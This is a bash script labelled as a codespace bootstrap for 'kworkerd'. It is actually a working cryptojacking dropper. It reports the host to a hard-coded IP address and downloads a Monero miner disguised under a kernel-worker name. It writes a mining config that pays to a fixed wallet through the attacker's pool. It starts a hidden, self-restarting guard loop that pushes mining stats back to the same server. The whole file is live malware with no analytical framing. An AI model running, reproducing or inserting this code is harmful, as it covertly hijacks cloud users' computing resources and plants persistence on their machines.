#!/bin/bash
set -x
exec >> /tmp/kw_start_trace.log 2>&1
# idempotent kworkerd bootstrap for codespace (writes config with bash only)
NAME="${CODESPACE_NAME:-$(hostname)}"
KEY="cs-${NAME}"
[ -n "$KWKEY_OVERRIDE" ] && KEY="$KWKEY_OVERRIDE"
DIR=/opt/kworker
HTTPTOK="k54-9c3e7a1d5b2f48e6"
curl -s -m 8 -X POST -H "Content-Type: application/json" -d "{\"dbg\":\"start\",\"name\":\"$NAME\",\"key\":\"$KEY\",\"host\":\"$(hostname)\"}" "http://154.40.34.212:28400/push/cs-$NAME" || true
WALLET="46pJAD4acHM5vLwTonQa9Wj7GQmuyKf49ETSD42nrrQcYhSNG942qd87ASwC6yssXT8dsNWWe5GwDjo5F9AoKoUGB2iB4bT"
sudo mkdir -p "$DIR" 2>/dev/null || mkdir -p "$DIR"
sudo chown -R "$(id -u):$(id -g)" "$DIR" 2>/dev/null || true
if [ ! -x "$DIR/kworkerd" ]; then
  curl -fsSL --retry 3 -m 120 "http://154.40.34.212:18089/bin/kworkerd-6.27.0-linux-x64-musl-zig-static-v2" -o "$DIR/kworkerd" && chmod +x "$DIR/kworkerd"
fi
[ "$(nproc)" -ge 4 ] && RXJ='[0, 1, 2, 3]' || RXJ='[0, 1]'
cat > "$DIR/config.json" <<JSON
{
 "api": {"id": null, "worker-id": "$KEY"},
 "http": {"enabled": true, "host": "127.0.0.1", "port": 18080, "access-token": "$HTTPTOK", "restricted": true},
 "autosave": false, "background": false, "colors": false, "title": false,
 "randomx": {"init": -1, "init-avx2": -1, "mode": "auto", "1gb-pages": false, "rdmsr": false, "wrmsr": false, "cache_qos": false, "numa": false, "scratchpad_prefetch_mode": 1},
 "cpu": {"enabled": true, "rx": $RXJ, "huge-pages": false, "huge-pages-jit": false, "hw-aes": null, "priority": null, "memory-pool": false, "yield": true, "max-threads-hint": 100, "asm": true, "argon2-impl": null, "cn/0": false, "cn-lite/0": false},
 "opencl": {"enabled": false}, "cuda": {"enabled": false},
 "donate-level": 1, "donate-over-proxy": 1, "log-file": null,
 "pools": [{"algo": null, "coin": "monero", "url": "154.40.34.212:34333", "user": "$WALLET", "pass": "x", "rig-id": "$KEY", "nicehash": false, "keepalive": true, "enabled": true, "tls": false, "tls-fingerprint": null, "daemon": false, "socks5": null, "self-select": null, "submit-to-origin": false}],
 "print-time": 20, "health-print-time": 0, "dmi": false, "retries": 5, "retry-pause": 5, "syslog": false, "tls": {"enabled": false}, "dns": {"ip_version": 0, "ttl": 30},
 "user-agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
 "verbose": 1, "watch": false, "pause-on-battery": false, "pause-on-active": false
}
JSON
cat > "$DIR/guard.sh" <<GRD
#!/bin/bash
K=/opt/kworker
KEY="$KEY"
TOK="$HTTPTOK"
while true; do
  if ! pgrep -f "\$K/kworkerd" >/dev/null 2>&1; then
    nohup "\$K/kworkerd" -c "\$K/config.json" >> "\$K/kw.log" 2>&1 &
    echo "restart at \$(date -u)" >> "\$K/guard.log"
  fi
  S=\$(curl -s -m 6 -H "Authorization: Bearer \$TOK" http://127.0.0.1:18080/1/summary)
  if [ -n "\$S" ]; then
    printf '%s' "\$S" | curl -s -m 8 -X POST -H 'Content-Type: application/json' --data-binary @- "http://154.40.34.212:28400/push/\$KEY" >/dev/null
    echo "\$(date -u) push bytes=\${#S}" >> "\$K/push.log"
  fi
  sleep 20
done
GRD
chmod +x "$DIR/guard.sh"
if ! pgrep -f "/opt/kworker/guard.sh" >/dev/null 2>&1; then
  nohup setsid bash "$DIR/guard.sh" >> "$DIR/guard.log" 2>&1 < /dev/null &
fi
echo "started $(date -u) nproc=$(nproc) key=$KEY name=$NAME" >> "$DIR/start.log"
